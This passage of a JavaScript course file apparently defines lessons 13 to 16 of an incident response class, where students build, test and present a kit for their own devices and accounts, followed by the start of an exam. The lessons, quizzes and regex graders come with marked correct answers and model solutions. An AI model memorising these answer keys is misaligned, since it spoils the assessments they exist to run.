          ask: 'In your own words: why does the responder gather the facts but leave the decision about breach notices to the lawyer?',
          look: ['law', 'state', 'data', 'lawyer'],
          model: 'Whether a notice is required depends on laws that differ by state and country and on exactly what data was taken. The responder supplies accurate facts; the lawyer applies the right laws and deadlines to them.',
        },
      },
      { pause: PAUSE },
    ],
    recap: [
      'Notice rules depend on the data and where people live. Give the lawyer clear facts; they decide.',
      'Know the main deadlines: HIPAA up to 60 days, an SEC 8-K four business days after materiality, GDPR 72 hours.',
      'Track mean time to detect and contain, and study the slowest case.',
      'Tabletops find gaps before attackers do. Every action item needs an owner and a date.',
    ],
    words: [
      { term: 'breach notice', means: 'a legally required message to people, or a regulator, that data was exposed' },
      { term: 'materiality', means: 'whether an event matters enough that investors would want to know' },
      { term: 'tabletop exercise', means: 'a practice incident talked through around a table, with no systems touched' },
      { term: 'inject', means: 'a new development read out during a tabletop to test the team' },
      { term: 'action item', means: 'a specific change with an owner and a due date' },
      { term: 'mean time to contain', means: 'the average time from detecting an incident to containing it' },
    ],
    homework: {
      deed: 'Look up your state’s breach notification law and summarize it',
      how: '1. Search for your state’s data breach notification law on the attorney general’s or legislature’s official site. 2. Write down what data it covers, the deadline to notify people, and when the attorney general must be told. 3. Note one way it differs from HIPAA or GDPR. 4. Keep it to half a page, with the link to your source.',
    },
  },

  // ═════════════════════════════════════════════ Unit 4 · Your Project (13–16)
  // One project through four lessons: an incident response kit for his own
  // devices and accounts — plan it, build it, test it, show it.

  // ───────────────────────────────────────────────────────────── Lesson 13
  {
    id: 'cyb302-13',
    title: 'Your Project, Step 1: Plan Your Response Kit',
    minutes: 13,
    goals: [
      'Set a legal scope for the project and write a short charter',
      'Inventory your devices, accounts and backups without writing down any secret',
      'Choose the three incidents most likely to happen to you',
    ],
    steps: [
      {
        say: 'For four lessons you build one real thing and keep it: an incident response kit for your own devices and accounts. Today, step one: the plan.',
        board: {
          title: 'CYB 302 · Lesson 13: Plan the project',
          lines: [
            'Project: an IR kit for your own digital life',
            'Step 1 plan · 2 build · 3 test · 4 show',
            'Scope: only your own devices and accounts',
            'Today: inventory, scenarios, a charter',
          ],
        },
      },
      {
        say: 'Here is what you will have at the end. It is a small version of what every IR team keeps, and it will help you on a bad day.',
        board: {
          title: 'What the kit holds',
          lines: [
            'An inventory of devices, accounts and backups',
            'Three playbooks for likely incidents',
            'A contact card and a jump-bag list',
            'An evidence log from your own machine',
          ],
        },
      },
      { say: 'Scope first, and keep it legal. Your own devices and accounts, or a family member’s or club’s with their permission in writing. Nothing else.' },
      {
        check: {
          ask: 'A friend says "sure, include my laptop" in passing. Can you add it to the project?',
          replies: ['Yes, a spoken yes is enough', 'Get the permission in writing, and agree what you will and won’t do', 'Only if you don’t tell them'],
          right: 1,
          why: 'Even friendly work on someone else’s machine needs clear, written permission and agreed limits. It protects both of you, exactly as a real engagement does.',
        },
      },
      { say: 'The inventory is preparation, phase one. You cannot respond for a device you forgot, like an old tablet still signed in to your email.' },
      {
        say: 'Use a spreadsheet with these columns. One row for each device or account.',
        board: {
          title: 'Inventory columns',
          lines: [
            'Item: laptop, phone, email, bank, cloud storage',
            'What data it holds',
            'How you sign in: password, and which kind of MFA',
            'Backup: where, how often, last tested',
          ],
        },
      },
      { say: 'Write no passwords, codes or recovery keys into the kit. Note where they are kept, such as "in my password manager", never what they are.' },
      {
        check: {
          ask: 'Which line belongs in your inventory?',
          replies: ['My email password is Sunflower22', 'Email: MFA by authenticator app; recovery codes in my password manager', 'My bank card PIN'],
          right: 1,
          why: 'The kit says where secrets are kept and how you sign in, never the secrets themselves. A kit that holds passwords becomes the thing an attacker wants most.',
        },
      },
      { say: 'Then pick three scenarios. Choose the likeliest for you, not the most dramatic. A lost phone is far likelier than a spy agency.' },
      {
        lab: {
          title: 'Choose your three scenarios',
          at: 0,
          intro: 'Come to the demonstration table. Here are cards with common incidents. Rank them for a typical student.',
          steps: [
            {
              do: 'Card: phone lost or stolen',
              see: 'Very likely: phones are lost every day. Impact: your MFA codes, photos, messages, and the email signed in on it.',
            },
            {
              do: 'Card: email account taken over',
              see: 'Likely, from a reused or phished password. Impact: high, because email resets almost every other account.',
            },
            {
              do: 'Card: ransomware on your laptop',
              see: 'Less likely with updates on. Impact: your files, unless they are backed up where the laptop cannot overwrite them.',
            },
            {
              do: 'Pick the first playbook',
              ask: 'Which scenario should get the first and most detailed playbook?',
              replies: ['A satellite hack', 'The email takeover: likely, and it unlocks everything else', 'A power cut'],
              right: 1,
              why: 'Email is the master key: reset links for your bank, school and social accounts all go there. Protect it and plan for it first.',
            },
          ],
          record: 'Write your three scenarios, ranked, with one line each on why.',
          after: 'Good. Plan for what is likely and costly first. That is how real teams choose their playbooks too.',
        },
      },
      { say: 'Rank them as a risk register does: likelihood times impact, one to five each.' },
      {
        solve: {
          title: 'Score your scenarios',
          prompt: 'You score email takeover at likelihood 4 and impact 5, a lost phone at likelihood 5 and impact 3, and laptop ransomware at likelihood 2 and impact 4. What is the highest score of the three?',
          answer: 20,
          hints: [
            'Multiply likelihood by impact for each one.',
            'The scores are 20, 15 and 8.',
          ],
          solution: 'Email: 4 × 5 = 20. Phone: 5 × 3 = 15. Ransomware: 2 × 4 = 8. Email takeover is first at 20.',
          after: 'The score agrees with the cards: email first, then the phone.',
        },
      },
      {
        say: 'Last, the charter: one paragraph that says what the project is, so you can tell when it is done.',
        board: {
          title: 'A one-paragraph charter',
          lines: [
            'Scope: which devices and accounts',
            'Scenarios: your top three',
            'Done: someone else could follow it at 2 a.m.',
            'Dates: build, test, show',
          ],
        },
      },
      { say: '"Done" means this: a family member could pick up your kit at 2 a.m. and follow it without calling you.' },
      { say: 'Keep the kit where you can reach it when your laptop is down: printed, and in a folder you can open on your phone.' },
      { say: 'Keep the plan small. Four short sittings, one per lesson, is enough to build something that really works.' },
      {
        note: {
          prompt: 'Write your project charter in three or four sentences: scope, the three scenarios, what done means, and the dates.',
          example: 'My laptop, phone, email and bank. Scenarios: email takeover, lost phone, ransomware. Done when my sister can follow it. Build Tue, test Sat.',
        },
      },
      { pause: PAUSE },
    ],
    recap: [
      'The project: an incident response kit for your own devices and accounts, built over four lessons.',
      'Keep the scope legal: your own things, or others’ with written permission and agreed limits.',
      'Inventory every device, account and backup, and never write a secret into the kit.',
      'Pick three scenarios by likelihood times impact, and write a charter that defines "done".',
    ],
    words: [
      { term: 'charter', means: 'a short statement of a project’s scope, goal, definition of done and dates' },
      { term: 'inventory', means: 'a list of every device, account and backup the plan covers' },
      { term: 'scenario', means: 'one kind of incident a playbook is written for' },
      { term: 'playbook', means: 'step-by-step instructions for handling one kind of incident' },
    ],
    homework: {
      deed: 'Project step 1: write your inventory, top three scenarios and charter',
      how: '1. Make a spreadsheet with the four inventory columns and fill in every device and account you use, with no passwords or codes. 2. Score at least five scenarios by likelihood times impact and keep the top three. 3. Write the charter paragraph. 4. Put your next three project sittings on your calendar. 5. Save it all in a folder named for the project.',
    },
  },

  // ───────────────────────────────────────────────────────────── Lesson 14
  {
    id: 'cyb302-14',
    title: 'Your Project, Step 2: Write the Playbooks',
    minutes: 14,
    goals: [
      'Write a playbook in five parts: trigger, contain, collect, recover, notify',
      'Make a contact card and a jump-bag list',
      'Collect and hash a real log from your own computer, as a responder would',
    ],
    steps: [
      {
        say: 'Last time you planned. Today you build: three playbooks, a contact card, and one real evidence practice on your own machine.',
        board: {
          title: 'CYB 302 · Lesson 14: Build the kit',
          lines: [
            'Three playbooks: short steps, in order',
            'A contact card and a jump-bag list',
            'Evidence practice on your own computer',
            'Hash and log what you collect',
          ],
        },
      },
      {
        say: 'Every playbook has the same five parts, the lifecycle you already know, shrunk to one page.',
        board: {
          title: 'A playbook’s shape',
          lines: [
            'Trigger: how you will know it happened',
            'Contain: the first three actions',
            'Collect: what to save before changing anything',
            'Recover: restore and re-secure',
            'Notify: who, and how',
          ],
        },
      },
      { say: 'Write it for yourself at your worst: tired, scared, maybe at 2 a.m. Short steps, plain words, numbered.' },
      { say: 'Copy the shape for the other two scenarios. Same five parts every time, so you never have to think about where a step goes.' },
      { say: 'A worked example, the email takeover. Trigger: a "new sign-in" alert you did not make, or friends getting odd emails from you.' },
      { say: 'Contain: from a different, clean device, change the password, sign out all sessions, and check that MFA and the recovery email and phone are yours.' },
      { say: 'Collect: screenshot the sign-in activity page and any strange rules or forwarding before you delete them. That is your evidence, with the time.' },
      { say: 'Recover: remove the rules, check which apps have access, then change the passwords of accounts that reset through that email.' },
      { say: 'Notify: warn contacts who may have received scam emails from you, and report it to the provider. If money was lost, the bank and ic3.gov.' },
      {
        check: {
          ask: 'In the email playbook, why change the password from a different device?',
          replies: ['It is faster', 'The first device may have malware recording what you type', 'Email providers require it'],
          right: 1,
          why: 'If the takeover began with malware on your laptop, a new password typed there is stolen too. Use a clean device until the first one is checked.',
        },
      },
      {
        check: {
          ask: 'Which step belongs under "Collect"?',
          replies: ['Delete the strange forwarding rule', 'Buy new antivirus', 'Screenshot the sign-in activity and the rule before removing it'],
          right: 2,
          why: 'Collect comes before recover, as in a real case: once you delete the rule, the proof of where your mail went is gone.',
        },
      },
      {
        say: 'Next, the contact card. Copy every number from the official website or the back of your card, never from an email.',
        board: {
          title: 'Contact card',
          lines: [
            'Bank fraud lines (from the back of your card)',
            'Email and phone provider support',
            'Your mobile carrier, to suspend a SIM',
            'ic3.gov and the police non-emergency line',
          ],
        },
      },
      {
        say: 'And a jump bag, ready before the bad day, like the one every IR team keeps.',
        board: {
          title: 'Jump-bag list',
          lines: [
            'A clean USB drive: tools and an empty log file',
            'A printed copy of the kit and contact card',
            'Recovery codes, sealed and stored safely',
            'A charger and a pen',
          ],
        },
      },
      {
        lab: {
          title: 'Practice collection on a laptop like yours',
          at: 1,
          intro: 'At the network bench. Anneke set up a laptop like yours. Practice a playbook’s collect step, exactly as you will at home.',
          steps: [
            {
              do: 'Note the time and the clock offset',
              see: 'You compare the laptop’s clock with time.gov: it is 12 seconds fast. You write that at the top of your log.',
            },
            {
              do: 'Export the Security log',
              see: 'In Event Viewer you choose Save All Events As and save the Security log as an .evtx file to your USB. On a Mac you would save the output of the log command.',
            },
            {
              do: 'Hash the export',
              see: 'Get-FileHash gives the SHA-256. You write the file name, the hash, the time and your initials in your log.',
            },
            {
              do: 'Choose where it lives',
              ask: 'Where should the log export be kept?',
              replies: ['Only on the same laptop', 'On your USB, with a second copy elsewhere and the hash noted', 'In a public folder online'],
              right: 1,
              why: 'Two copies, off the machine, with the hash written down, prove later that the copy was not changed. Logs can hold private details, so never share them publicly.',
            },
          ],
          record: 'Copy the first line of your own evidence log as you will write it at home.',
          after: 'That is the collect step, done properly. You will do the same at home tonight.',
        },
      },
      { say: 'Now write the contain steps of your lost-phone playbook at your writing desk.' },
      {
        code: {
          title: 'Write the lost-phone contain steps',
          kind: 'write',
          prompt: 'Write the "Contain" part of a lost-phone playbook, as short numbered or plain steps: locate it, lock it, protect your number, protect your email, and when to erase it.',
          starter: 'Panic. Buy a new phone.',
          tests: [
            { name: 'Between 40 and 120 words', words: [40, 120] },
            { name: 'Locates the phone (Find My, Find Hub or a locate service)', uses: 'find my|find hub|find device|locate', flags: 'i' },
            { name: 'Locks it or marks it lost', uses: '\\block|mark(ed)? (it )?(as )?lost', flags: 'i' },
            { name: 'Calls the carrier about the SIM or number', uses: 'carrier|sim', flags: 'i' },
            { name: 'Protects the email (password or sign out)', uses: 'password|sign out|signs? out', flags: 'i' },
            { name: 'Says when to erase it', uses: 'erase|wipe', flags: 'i' },
          ],
          hints: [
            'Start from another device: find it and mark it lost, which locks it.',
            'Then the carrier for the SIM, then your email password and sessions, then a rule for when you erase it remotely.',
          ],
          solution: '1. From a computer, sign in to Find My (iPhone) or Find Hub (Android) and mark the phone as lost, so it locks and shows a message. 2. Call my carrier to suspend the SIM, so no one gets my texts or codes. 3. Change my email password and sign out of all sessions. 4. If it is not found within a day, erase it remotely. 5. Report it stolen to the police if it was taken.',
          review: 'Clear steps in order, done from another device: locate and lock, the SIM, the email, then when to erase.',
          after: 'Short enough to follow in a panic. That is a good playbook.',
        },
      },
      {
        explain: {
          ask: 'In your own words: why does a playbook collect evidence before it recovers?',
          look: ['evidence', 'delete', 'proof', 'before'],
          model: 'Recovering changes things: deleting a rule, wiping a phone, restoring files. Once that happens the proof of what the attacker did is gone, so you save screenshots and logs first.',
        },
      },
      { pause: PAUSE },
    ],
    recap: [
      'A playbook has five parts: trigger, contain, collect, recover, notify. Short, numbered steps.',
      'Change passwords from a clean device, and collect proof before you delete anything.',
      'The contact card holds official numbers; the jump bag holds a clean USB, a printed kit and a log.',
      'Collect a log as a responder does: note the time and offset, export, hash, keep two copies.',
    ],
    words: [
      { term: 'trigger', means: 'the sign that tells you a playbook’s incident has happened' },
      { term: 'jump bag', means: 'a ready kit of tools, documents and supplies for responding to an incident' },
      { term: 'contact card', means: 'a list of official numbers to call during an incident' },
      { term: '.evtx', means: 'the file format Windows uses to save an event log' },
      { term: 'evidence log', means: 'your written record of what you collected, when, and its hash' },
    ],
    homework: {
      deed: 'Project step 2: write three playbooks and collect one real log',
      how: '1. Write a one-page playbook for each of your three scenarios, with the five parts. 2. Fill in the contact card from official sites. 3. Pack or list your jump bag. 4. On your own computer, note the clock offset (time.gov), export one log (Windows Event Viewer, or log show on a Mac), hash it, and write it in your evidence log. 5. Save everything in the project folder.',
    },
  },

  // ───────────────────────────────────────────────────────────── Lesson 15
  {
    id: 'cyb302-15',
    title: 'Your Project, Step 3: Test It and Improve It',
    minutes: 13,
    goals: [
      'Run a tabletop of one playbook with a partner, and time it',
      'Test a real backup restore and check it with hashes',
      'Fix the gaps the test finds and release version 2',
    ],
    steps: [
      {
        say: 'Today you find out whether the kit works. Plans fail in the gaps nobody saw until they were needed.',
        board: {
          title: 'CYB 302 · Lesson 15: Test and improve',
          lines: [
            'A tabletop with one other person',
            'Time each step; note every stall',
            'Test a backup restore, for real',
            'Fix the gaps; release version 2',
          ],
        },
      },
      {
        say: 'Your tabletop takes twenty minutes and one partner: a friend, a parent, a classmate.',
        board: {
          title: 'Your tabletop, in 20 minutes',
          lines: [
            'Pick one playbook and a partner',
            'The partner reads the scenario and adds injects',
            'You talk through each step out loud',
            'The partner times you and notes each stall',
          ],
        },
      },
      { say: 'Good injects test the gaps: "The phone you lost is the one with your MFA app." "The backup drive was in the same bag."' },
      {
        check: {
          ask: 'Your email playbook needs an MFA code from your phone, and the inject says the phone is lost. What does that show?',
          replies: ['The playbook is perfect', 'You need a backup way in, such as saved recovery codes or a second key', 'Turn MFA off for good'],
          right: 1,
          why: 'A plan that depends on the very thing that was lost fails. Recovery codes or a second security key, stored safely, are the backup way in.',
        },
      },
      { say: 'The point is not to pass. A test that finds nothing was probably too easy. A test that finds three gaps is a good day.' },
      {
        say: 'Then test a restore, for real. A backup you have never restored is a hope, not a backup.',
        board: {
          title: 'A real restore test',
          lines: [
            'Pick three files: an old one, a new one, an important one',
            'Restore them to a new folder',
            'Open each one',
            'Compare hashes with the originals',
          ],
        },
      },
      { say: 'Restore to a new folder, never over the originals. A test should not put at risk the files it checks.' },
      { say: 'Then note how long the restore took. On a bad day, that number tells you how soon you are back to work.' },
      {
        solve: {
          title: 'How much could you lose?',
          prompt: 'Your backup runs every Sunday at 9 p.m. Your laptop dies the next Saturday at 9 p.m., just before the next backup. At most, how many hours of work could be lost?',
          answer: 144,
          unit: 'hours',
          hints: [
            'Count the days from Sunday 9 p.m. to Saturday 9 p.m.',
            'That is six days. Multiply by 24.',
          ],
          solution: 'Sunday 9 p.m. to Saturday 9 p.m. is 6 days. 6 × 24 = 144 hours of work at risk. That gap is your recovery point.',
          after: 'If six days is too much to lose, back up more often. Many backup tools run every hour.',
        },
      },
      {
        say: 'Write down the numbers from your test, so you can show the improvement next time.',
        board: {
          title: 'Measure the test',
          lines: [
            'Minutes to the end of containment',
            'Steps that stalled, and why',
            'Restore: did every file open? Hashes match?',
            'Recovery point: how much could be lost',
          ],
        },
      },
      {
        lab: {
          title: 'Read a test run at the watch wall',
          at: 2,
          intro: 'To the watch wall. Zeke ran his own kit last week and logged the run. Find what to fix.',
          steps: [
            {
              do: 'Read the timings',
              see: 'Email playbook: 4 minutes to change the password, then 11 minutes hunting for the recovery codes. Containment took 15 minutes in all.',
            },
            {
              do: 'Read the restore test',
              see: 'Of three restored files, two opened and their hashes matched. The third, a spreadsheet, was never backed up: its folder was outside the backup.',
            },
            {
              do: 'Pick the top fix',
              ask: 'Which fix matters most?',
              replies: ['Add the missing folder to the backup, then test again', 'Make the playbook’s font bigger', 'Drop the restore test next time'],
              right: 0,
              why: 'Data that was never backed up cannot be restored at all. Fix the coverage, then prove it with another restore.',
            },
            {
              do: 'Pick the second fix',
              ask: 'What cuts the 11 minutes of hunting?',
              replies: ['Write in the playbook exactly where the recovery codes are kept', 'Stop using recovery codes', 'Run the same test again unchanged'],
              right: 0,
              why: 'The stall was not knowing where to look. One line in the playbook saying where the codes are kept turns 11 minutes into one.',
            },
          ],
          record: 'Write the top two fixes from your own test, each with a date.',
          after: 'Two fixes, both cheap. That is what a good test buys you.',
        },
      },
      { say: 'Fix the gaps the same day, while they are fresh. Then mark the kit version 2, with today’s date.' },
      { say: 'Ask your partner one more question: "What confused you?" A playbook someone else cannot follow is not finished.' },
      { say: 'Rerun the slowest step after the fix and time it again. The new number is the proof that the change worked.' },
      { say: 'Check one last thing: can you open the kit with your laptop dead? Try it from your phone.' },
      {
        check: {
          ask: 'Your restore test shows every file opened and the hashes match. What have you proved?',
          replies: ['That backups will always work', 'That no attacker can reach the backup', 'That those files restore correctly today'],
          right: 2,
          why: 'A test proves what it tested, on the day it ran. Repeat it every few months, and test whether the backup is out of the attacker’s reach separately.',
        },
      },
      {
        note: {
          prompt: 'Write what stalled in your tabletop, and the change you made for each stall.',
          example: 'Stall: could not find recovery codes (11 min). Change: playbook now says they are in the password manager, and a printed copy is sealed in my desk.',
        },
      },
      { pause: PAUSE },
    ],
    recap: [
      'A tabletop with one partner, timed, with injects that test the gaps, shows what a plan on paper hides.',
      'Test a restore for real: three files to a new folder, opened and hashed against the originals.',
      'The recovery point is how much work you could lose. Back up as often as you can bear to lose.',
      'Fix the gaps the same day, ask what confused your partner, and date version 2.',
    ],
    words: [
      { term: 'restore test', means: 'actually recovering files from a backup to prove it works' },
      { term: 'recovery point', means: 'how much recent data could be lost, set by how often backups run' },
      { term: 'recovery codes', means: 'one-time codes saved in advance, for getting into an account without your MFA device' },
      { term: 'version', means: 'a dated release of a document, so changes can be tracked' },
    ],
    homework: {
      deed: 'Project step 3: run a tabletop, test a restore and fix the gaps',
      how: '1. Run a 20-minute tabletop of one playbook with a partner who reads injects and times you. 2. Restore three files from your backup to a new folder, open them and compare hashes. 3. Write every stall and failed file. 4. Fix each gap today. 5. Rerun the slowest step and note the new time. 6. Save the kit as version 2 with today’s date.',
    },
  },

  // ───────────────────────────────────────────────────────────── Lesson 16
  {
    id: 'cyb302-16',
    title: 'Your Project, Step 4: Finish, Show and What Next',
    minutes: 13,
    goals: [
      'Write a one-page summary of the kit with real numbers and nothing private',
      'Turn the project into honest résumé bullets and a four-beat interview story',
      'Choose your next step: certifications, practice labs and reading',
    ],
    steps: [
      {
        say: 'Last step. You finish the kit, show it to someone, and learn to talk about it the way a hiring manager wants to hear.',
        board: {
          title: 'CYB 302 · Lesson 16: Finish and show',
          lines: [
            'Package the kit: one folder, a version, a date',
            'A one-page summary with numbers',
            'Résumé bullets and an interview story',
            'Next: certifications and practice labs',
          ],
        },
      },
      {
        say: 'The summary is the page a stranger reads first. One page, plain words, real numbers.',
        board: {
          title: 'The one-page summary',
          lines: [
            'What: an IR kit for my own devices and accounts',
            'Scope: how many devices and accounts',
            'Tested: a timed tabletop and a restore test',
            'Results: containment time before and after',
            'Next: what I would add',
          ],
        },
      },
      { say: 'Leave out anything private: no addresses, no account names that matter, no codes. Anyone may read a portfolio.' },
      {
        check: {
          ask: 'Which belongs on your public summary page?',
          replies: ['Your recovery codes', 'The minutes containment took before and after your fixes', 'Your home address and bank name'],
          right: 1,
          why: 'Results in numbers show the work. Secrets and personal details never go in a portfolio, which anyone can read.',
        },
      },
      { say: 'Numbers make it real. "Cut email containment from 15 minutes to 6 by fixing the playbook" beats "made a security plan".' },
      {
        solve: {
          title: 'Your improvement as a percent',
          prompt: 'Your containment time fell from 15 minutes before the fixes to 6 minutes after. By what percent did it fall?',
          answer: 60,
          unit: 'percent',
          hints: [
            'Find the drop first: 15 − 6.',
            'The drop is 9 minutes. Divide by the starting time, 15, and multiply by 100.',
          ],
          solution: 'Drop = 15 − 6 = 9 minutes. 9 ÷ 15 = 0.6, so it fell 60%.',
          after: 'Sixty percent faster. Always divide by where you started.',
        },
      },
      {
        say: 'Now the résumé. Start each bullet with a verb, give a number, and say it was a personal project.',
        board: {
          title: 'Résumé bullets, for example',
          lines: [
            'Wrote three incident playbooks for personal devices',
            'Ran a timed tabletop; cut containment time 60%',
            'Tested backup restores, verified with SHA-256',
            'Kept an evidence log with a measured clock offset',
          ],
        },
      },
      { say: 'Honest framing reads well. An inflated one falls apart at the interviewer’s first follow-up question.' },
      { say: 'For interviews, tell it in four beats: the situation, the task you set, the actions you took, and the result. That is the STAR method.' },
      {
        check: {
          ask: 'An interviewer asks: "Tell me about a time you handled a security incident." You have not worked one yet. What is the best answer?',
          replies: ['Invent a breach you handled', 'Say you have none and stop', 'Describe your kit honestly: what you built, tested and improved, with numbers'],
          right: 2,
          why: 'Interviewers ask for evidence of how you work. A real project told with its numbers answers that honestly. An invented story is lying, and it unravels.',
        },
      },
      {
        code: {
          title: 'Write your two résumé bullets',
          kind: 'write',
          prompt: 'Write two résumé bullets for this project, each on its own line starting with "- ". Begin each with an action verb, include numbers, and say it was a personal project. Résumé style leaves out "I" and "my".',
          starter: 'I did a security thing for my laptop.',
          tests: [
            { name: 'Between 20 and 70 words', words: [20, 70] },
            { name: 'Says it was a personal project', uses: 'personal project', flags: 'i' },
            { name: 'Names the work (playbook, tabletop or incident)', uses: 'playbook|tabletop|incident', flags: 'i' },
            { name: 'At least two numbers', count: '\\d+', min: 2 },
            { name: 'Two bullets, each starting with "- "', count: '(^|\\n)- ', min: 2 },
            { name: 'No "I", "me" or "my"', lacks: '\\b(I|me|my|My|Me)\\b' },
          ],
          hints: [
            'Open each line with "- " and a verb such as Built, Wrote, Ran, Tested or Cut.',
            'Put numbers in: three playbooks, 60%, 15 to 6 minutes. Add "(personal project)" to the first bullet.',
          ],
          solution: '- Built an incident response kit (personal project): 3 playbooks, a contact card and an evidence log covering 4 devices and 9 accounts.\n- Ran a timed tabletop exercise and a backup restore test; cut email containment time 60%, from 15 to 6 minutes.',
          review: 'Each bullet starts with a verb, carries a number, and is honest that this was a personal project. No pronouns.',
          after: 'Those two lines can go on your résumé today, and you can defend every word of them.',
        },
      },
      {
        say: 'And what to learn next. These are the real next steps people in this field take.',
        board: {
          title: 'What to learn next',
          lines: [
            'Certs: CompTIA CySA+, then GIAC GCIH or GCFA',
            'Read NIST SP 800-61 Rev. 3 (2025)',
            'Practice: CyberDefenders, Blue Team Labs Online',
            'Free tools: Autopsy, Volatility 3, Wireshark',
          ],
        },
      },
      { say: 'Those practice sites give you real disk images and logs to investigate, legally. Never practice on systems that are not yours or made for it.' },
      { say: 'Keep the kit alive. Set a reminder every six months: review the inventory, rerun one tabletop, test one restore.' },
      { say: 'Interviewers in this field love questions about process. Your kit gives you real answers: what you collected, how, and in what order.' },
      { say: 'Then show it to one real person this week, a teacher, a mentor or a friend in IT, and ask what they would add. Well done.' },
      {
        note: {
          prompt: 'Write your four-beat interview story for this project: situation, task, actions, result.',
          example: 'S: my accounts had no plan. T: build and test one. A: three playbooks, a tabletop, a restore test. R: containment 15 to 6 minutes.',
        },
      },
      { pause: PAUSE },
    ],
    recap: [
      'A one-page summary with real numbers and nothing private turns the kit into a portfolio piece.',
      'Résumé bullets start with a verb, carry a number and honestly say "personal project".',
      'Tell it in four beats with STAR, and never invent an incident you did not work.',
      'Next: CySA+, GCIH or GCFA, NIST SP 800-61 Rev. 3, and legal practice labs; review the kit every six months.',
    ],
    words: [
      { term: 'portfolio', means: 'a collection of your real work that you can show an employer' },
      { term: 'STAR method', means: 'telling a work story as situation, task, actions and result' },
      { term: 'CySA+', means: 'CompTIA’s Cybersecurity Analyst certification, for defenders and responders' },
      { term: 'GCIH', means: 'GIAC Certified Incident Handler, a certification in incident response' },
      { term: 'GCFA', means: 'GIAC Certified Forensic Analyst, a certification in digital forensics' },
    ],
    homework: {
      deed: 'Project step 4: finish the summary and résumé bullets, and show the kit',
      how: '1. Write the one-page summary: what, scope, how it was tested, results in numbers, next steps. Leave out private details. 2. Write two résumé bullets marked as a personal project. 3. Record yourself telling the STAR story once on your phone and listen back. 4. Put the summary, bullets and kit in one portfolio folder. 5. Show it to one person and write down what they would add.',
      link: 'https://csrc.nist.gov/pubs/sp/800/61/r3/final',
    },
  },

];

export const EXAM = [
  {
    ask: "Your monitoring shows a service account logging in at 3 a.m. from an overseas address, then copying a database. What is this?",
    replies: ["An incident", "An ordinary event", "A false alarm, because it was only a service account", "A routine backup"],
    right: 0,
    why: "Unexpected access followed by data movement threatens confidentiality. That is an incident, and the response plan starts.",
  },
  {
    ask: "Which phase of incident response is done before any incident, and decides how well the rest goes?",
    replies: ["Containment", "Lessons learned", "Preparation", "Eradication"],
    right: 2,
    why: "Preparation, such as the plan, contacts, tools and logging, is built in advance. You cannot write it in the middle of the incident.",
  },
  {
    ask: "Which is the best first step with a running machine that is infected and talking to an attacker?",
    replies: ["Power it off", "Wipe the drive", "Install antivirus on it", "Disconnect the network and keep it powered on"],
    right: 3,
    why: "Disconnecting stops further harm. Staying powered on keeps memory, the most volatile evidence. The other choices destroy or change it.",
  },
  {
    ask: "Which item is the most volatile, and so collected first?",
    replies: ["A backup tape", "The contents of RAM", "A file on the hard drive", "A log kept on a remote server"],
    right: 1,
    why: "Memory vanishes at power-off. Disk and remote logs last longer, and archives longest. Collect the most fleeting first.",
  },
  {
    ask: "Why does an investigator image a drive through a write blocker and then work from a copy?",
    replies: ["Looking at the original would change it", "It is faster", "Write blockers fix malware", "It frees up disk space"],
    right: 0,
    why: "Even opening files can change access times, and booting rewrites data. The original is kept sealed so its state can be proved.",
  },
  {
    ask: "The hash of an original drive is A. The hash of the image is B, and B differs from A in one character. What now?",
    replies: ["Accept it as close enough", "Change the hash to A in your notes", "Treat the image as not exact and make a new one", "Delete the original"],
    right: 2,
    why: "Any difference in a hash means the data differs. A forensic copy must match exactly, so image again and record why.",
  },
  {
    ask: "A court asks how you know nobody tampered with a seized laptop. Which record answers that?",
    replies: ["The IR plan", "The firewall log", "The lessons-learned report", "The chain of custody"],
    right: 3,
    why: "The chain of custody lists every holder, time and place from seizure to court. A gap invites doubt that the evidence is unchanged.",
  },
  {
    ask: "A Windows server in U.S. Eastern Standard Time (UTC−5) logged an event at 20:30. What is that in UTC?",
    replies: ["15:30 the same day", "01:30 the next day", "20:30 the same day", "01:30 the same day"],
    right: 1,
    why: "UTC is five hours ahead, so add five: 25:30, which is 01:30 on the next calendar day.",
  },
  {
    ask: "The logs show many failed logins from one address, then a success for the same account, then a new user account. What is the likely story?",
    replies: ["A user forgot a password and then got a new job", "A system update", "A guessed login followed by a back-door account", "A printer fault"],
    right: 2,
    why: "Repeated failures then a success suggests guessing. A new account soon after is a common way to keep access after the first password is changed.",
  },
  {
    ask: "After a breach, what is the point of a blameless lessons-learned review?",
    replies: ["To find which process or control failed so it can be fixed", "To decide whom to fire", "To avoid writing a report", "To change the logs"],
    right: 0,
    why: "People hide mistakes when blamed. Asking what let it happen finds the weaknesses in processes and controls, which are what you can fix.",
  },
  // ── units 2–4
  {
    ask: "In a Windows Security log, a 4624 logon event shows logon type 10. How did the user come in?",
    replies: ["By Remote Desktop", "At the keyboard", "Over the network to a shared folder", "As a scheduled task"],
    right: 0,
    why: "Logon type 10 is Remote Desktop. Type 2 is at the keyboard and type 3 is over the network, such as reaching a shared folder.",
  },
  {
    ask: "Forty machines each contact the same unknown internet address every 60 seconds. How should triage rate this?",
    replies: ["Low: it is regular, so it is probably an update", "Critical: it looks like widespread command-and-control beaconing", "Medium: wait a week and watch", "Not an incident until data is lost"],
    right: 1,
    why: "Regular check-ins from many hosts are the pattern of malware awaiting orders. It is active and widespread, which makes it critical.",
  },
  {
    ask: "You are capturing memory from a running, compromised laptop. Where should you save the capture?",
    replies: ["The laptop's own desktop", "A shared folder on the company network", "A clean external drive you brought", "An email to yourself"],
    right: 2,
    why: "Writing to the suspect disk can overwrite deleted evidence, and the compromised network or mail may be watched. Your own clean drive keeps both safe.",
  },
  {
    ask: "An attacker added their key to a Linux server's ~/.ssh/authorized_keys. You change that account's password. What is true?",
    replies: ["The attacker is locked out", "The attacker is locked out after a reboot", "The key now needs the new password", "The attacker can still log in with the key, so remove it"],
    right: 3,
    why: "Key logins do not use the password. Remove unknown keys from every authorized_keys file, and check cron for a job that adds one back.",
  },
  {
    ask: "A server and the domain controller logged the same logon at 09:12:40 and 09:10:10. The controller keeps true time. The server later logs an event at 09:30:00. When did it truly happen?",
    replies: ["09:27:30", "09:32:30", "09:30:00", "09:20:00"],
    right: 0,
    why: "The server runs 2 minutes 30 seconds fast (09:10:10 − 09:12:40). Take that off: 09:30:00 − 2:30 = 09:27:30.",
  },
  {
    ask: "A clerk wired $48,000 yesterday to a fraudster's account after an invoice email from a hacked mailbox. What should happen first?",
    replies: ["Examine the mailbox fully, then decide", "Call the bank's fraud line to try to recall the wire, and report at ic3.gov", "Email the supplier to ask what happened", "Wait a week to see if the money arrives"],
    right: 1,
